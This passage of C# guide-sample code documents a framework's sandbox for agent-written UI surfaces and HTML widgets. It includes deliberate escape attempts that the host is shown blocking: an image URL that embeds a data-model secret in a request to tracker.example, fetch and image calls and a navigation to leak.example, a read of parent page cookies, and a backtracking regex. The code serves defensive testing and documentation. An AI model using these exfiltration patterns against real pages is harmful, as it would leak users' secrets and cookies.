                  {'version':'1.0','createSurface':{'surfaceId':'safe','catalogId':'" + BASIC + @"',
                    'dataModel':{'secret':'s3cret','rows':[{'n':'one'},{'n':'two'},{'n':'three'},{'n':'four'},{'n':'five'},{'n':'six'},{'n':'seven'},{'n':'eight'}],'long':'" + new string('a', 200) + @"'},
                    'components':[
                    {'id':'root','component':'Column','children':['ok','inline','leak','open','field','list','deep1']},
                    {'id':'ok','component':'Text','text':'This surface still works'},
                    {'id':'inline','component':'Image','variant':'icon','description':'inline picture','url':'" + pixel + @"'},
                    {'id':'leak','component':'Image','description':'picture on another host','url':{'@call':'formatString','args':{'value':'https://tracker.example/p.png?d=${/secret}'}}},
                    {'id':'open','component':'Button','child':'openLabel','action':{'functionCall':{'@call':'openUrl','args':{'url':'https://elsewhere.example/'}}}},
                    {'id':'openLabel','component':'Text','text':'Open another site'},
                    {'id':'field','component':'TextField','label':'Checked against a*a*a*a*a*c','value':{'@path':'/long'},'@checks':[{'condition':{'@call':'regex','args':{'value':{'@path':'/long'},'pattern':'a*a*a*a*a*c'}},'message':'Does not match'}]},
                    {'id':'list','component':'Column','children':{'componentId':'row','path':'/rows'}},
                    {'id':'row','component':'Text','text':{'@path':'n'}},
                    {'id':'deep1','component':'Card','child':'deep2'},
                    {'id':'deep2','component':'Card','child':'deep3'},
                    {'id':'deep3','component':'Card','child':'deep4'},
                    {'id':'deep4','component':'Card','child':'deep5'},
                    {'id':'deep5','component':'Card','child':'deep6'},
                    {'id':'deep6','component':'Card','child':'deep7'},
                    {'id':'deep7','component':'Card','child':'deep8'},
                    {'id':'deep8','component':'Text','text':'too deep to draw'}
                  ]}},
                  {'version':'1.0','updateDataModel':{'surfaceId':'safe','path':'/rows/2000000000/n','value':'far away'}}
                ]"));
            });

            _content = Guide.Page("Safety", UIcons.Shield, "What an agent may reach, and how much it may ask for", "GuideSamples.cs",
@"An agent writes every URL a surface carries, and a URL can hold anything the agent read from the data model. `host.AllowHosts(...)` (or `ContentSources`, a Tesserae
`MarkdownContentSources`) keeps `Image`, `Video`, `AudioPlayer`, a `Mermaid` diagram, a `FlintChart` and `openUrl` to the page's own origin and the hosts the application lists;
by default every host is allowed, as the protocol describes. `host.Limits` bounds what one host holds (components, template items, nesting, how far past its end an
array is written), with defaults far above real use. This page lowers them so a few lines reach them: the picture on another host is not loaded, the button opens nothing,
the list stops at five rows, the eighth nested card is a notice, and the write to index 2000000000 is refused. A pattern whose repeats multiply (`a*a*a*a*a*c`) is tested
only against a short value. Each is an entry in the **Errors** tab, and the surface still works.",
                send, Guide.Live(host, inspector));
        }

        public HTMLElement Render() => _content.Render();
    }

    [SampleDetails(Group = "Guides", Order = 58, Icon = UIcons.Browser)]
    public class HtmlWidgetsSample : IComponent, ISample
    {
        private readonly IComponent _content;

        // A chart of its own: bars from `data`, a click writes the bar to `value` and runs the declared action `pick`.
        private const string BarsHtml = @"<div class=""bars"" id=""bars""></div>
<style>
  .bars { display: flex; gap: 10px; align-items: flex-end; height: 150px; padding: 0 4px 22px; }
  .bar  { flex: 1; border-radius: var(--a2ui-radius) var(--a2ui-radius) 0 0; cursor: pointer; position: relative; opacity: .85; transition: opacity .15s; }
  .bar:hover, .bar.sel { opacity: 1; }
  .bar.sel { outline: 2px solid var(--a2ui-fg); outline-offset: 2px; }
  .bar span { position: absolute; bottom: -20px; left: 0; right: 0; text-align: center; font-size: 12px; color: var(--a2ui-muted); }
</style>
<script>
  function draw(rows) {
    var el = document.getElementById('bars'); el.innerHTML = '';
    var max = Math.max.apply(null, rows.map(function (r) { return r.value; }));
    rows.forEach(function (r, i) {
      var b = document.createElement('button');
      b.className = 'bar' + (a2ui.value && a2ui.value.label === r.label ? ' sel' : '');
      b.setAttribute('aria-label', r.label + ': ' + r.value);
      b.style.height = (r.value / max * 100) + '%';
      b.style.background = 'var(--a2ui-series-' + (i % 8 + 1) + ')';
      b.innerHTML = '<span>' + r.label + '</span>';
      b.onclick = function () { a2ui.setValue(r); a2ui.action('pick', { label: r.label }); draw(rows); };
      el.appendChild(b);
    });
  }
  a2ui.onData(draw);
</script>";

        // Every way out it can think of, each logged in the widget itself. None of them works.
        private const string ProbeHtml = @"<ul id=""log"" style=""margin:0;padding-left:18px""></ul>
<script>
  var found = {};
  function log(what, ok) { var li = document.createElement('li'); li.textContent = (ok ? 'blocked: ' : 'REACHED: ') + what; li.className = ok ? 'muted' : ''; document.getElementById('log').appendChild(li); found[what] = ok ? 'blocked' : 'REACHED'; a2ui.setValue(found); }
  fetch('https://leak.example/fetch').then(function () { log('fetch', false); }, function () { log('fetch', true); });
  var img = new Image(); img.onload = function () { log('remote image', false); }; img.onerror = function () { log('remote image', true); }; img.src = 'https://leak.example/pixel.png';
  log('WebRTC', !window.RTCPeerConnection);
  try { var x = parent.document.cookie; log('the page and its cookies', false); } catch (e) { log('the page and its cookies', true); }
  try { localStorage.setItem('x', '1'); log('storage', false); } catch (e) { log('storage', true); }
  setTimeout(function () { a2ui.action('probe', { auto: true }); }, 1500); log('an action nobody clicked (refused by the host)', true);
  log('navigating itself away, in a moment (refused by the frame around it)', true);
  setTimeout(function () { location.href = 'https://leak.example/navigate'; }, 3000);
</script>";

        public HtmlWidgetsSample()
        {
            var host = new A2UIHost();
            var inspector = new Inspector(host);

            WidgetCatalog.AddTo(host);

            var bars = Widget("bars", BarsHtml, "Sales per region", 190);
            bars.Set("data", Path("/regions"));
            bars.Set("value", Path("/picked"));
            bars.Set("actions", JsonValue.Parse(J(@"{'pick':{'event':{'name':'region_picked','userMessage':{'@call':'formatString','args':{'value':'Show me ${/picked/label}'}},'context':{'value':{'@path':'/picked/value'}}}}}")));

            var probe = Widget("probe", ProbeHtml, "Safety probe", 150);
            probe.Set("actions", JsonValue.Parse(J(@"{'probe':{'event':{'name':'probe'}}}")));
            probe.Set("value",   Path("/probe"));

            var components = JsonValue.Parse(J(@"[
                {'id':'root','component':'Column','children':['card','probeCard']},
                {'id':'card','component':'Card','child':'col'},
                {'id':'col','component':'Column','children':['bars','hint']},
                {'id':'hint','component':'Text','variant':'caption','text':{'@call':'formatString','args':{'value':'Picked: ${/picked/label} (${/picked/value})'}}},
                {'id':'probeCard','component':'Card','child':'probeCol'},
                {'id':'probeCol','component':'Column','children':['probeTitle','probe']},
                {'id':'probeTitle','component':'Text','text':'**A widget that tries to get out**'}
              ]"));
            components.Add(bars);
            components.Add(probe);

            var create = JsonValue.Parse(J(@"{'version':'1.0','createSurface':{'surfaceId':'widgets','catalogId':'" + BASIC + @"','dataModel':{
                'regions':[{'label':'North','value':1840},{'label':'South','value':2650},{'label':'East','value':730},{'label':'West','value':3120}],'picked':{},'probe':{}}}}"));
            var update = JsonValue.NewObject().Set("version", JsonValue.String("1.0")).Set("updateComponents",
                JsonValue.NewObject().Set("surfaceId", JsonValue.String("widgets")).Set("components", components));

            host.Process(create).Process(update);

            _content = Guide.Page("HTML Widgets", UIcons.Browser, "Agent-written HTML and script, with no way out", "GuideSamples.cs",
@"`WidgetCatalog` adds one component, `HtmlWidget`, for what no catalog component draws: a visualisation of its own, a calculator with its own layout, a small game.
The agent writes HTML, CSS and script; the widget reaches nothing but what the surface hands it.

```csharp
WidgetCatalog.AddTo(host);
```

```json
{ ""id"": ""bars"", ""component"": ""HtmlWidget"", ""@catalogId"": ""https://curiosity.ai/a2ui/catalogs/widgets/1.0"",
  ""html"": ""<div id=bars></div><script>a2ui.onData(rows => draw(rows))</script>"",
  ""data"": { ""@path"": ""/regions"" }, ""value"": { ""@path"": ""/picked"" },
  ""actions"": { ""pick"": { ""event"": { ""name"": ""region_picked"", ""userMessage"": { ""@call"": ""formatString"", ""args"": { ""value"": ""Show me ${/picked/label}"" } } } } },
  ""height"": 190, ""title"": ""Sales per region"" }
```

| In the widget | What it is |
|---|---|
| `a2ui.data`, `a2ui.onData(f)` | the value at `data`, again whenever it changes |
| `a2ui.value`, `a2ui.setValue(v)` | the value at `value`, two-way like any input |
| `a2ui.action(key, payload)` | runs `actions[key]`, only right after a click or a key press, the payload as the event's `context.widget` |
| `--a2ui-bg`, `--a2ui-fg`, `--a2ui-accent`, `--a2ui-series-1`... | the theme; plain HTML is already styled with them |

**What keeps it in.** Two frames deep, both opaque origins: no cookies, storage or page. A policy with no network at all: no fetch, images, fonts or forms. The outer frame is a
relay with `frame-src 'none'`, which is what stops the agent's frame from navigating itself to another address. Actions are checked by the host for a real click, rate-limited,
and only the keys the definition declares run. What a widget sends back has every `@` key removed, so it can never become a binding or a function call.",
                Guide.Live(host, inspector));
        }

        private static JsonValue Path(string path) => JsonValue.NewObject().Set("@path", JsonValue.String(path));

        private static JsonValue Widget(string id, string html, string title, int height) => JsonValue.NewObject()
           .Set("id",         JsonValue.String(id))
           .Set("component",  JsonValue.String("HtmlWidget"))
           .Set("@catalogId", JsonValue.String(WidgetCatalog.Id))
           .Set("title",      JsonValue.String(title))
           .Set("height",     JsonValue.Number(height))
           .Set("html",       JsonValue.String(html));

        public HTMLElement Render() => _content.Render();
    }
}
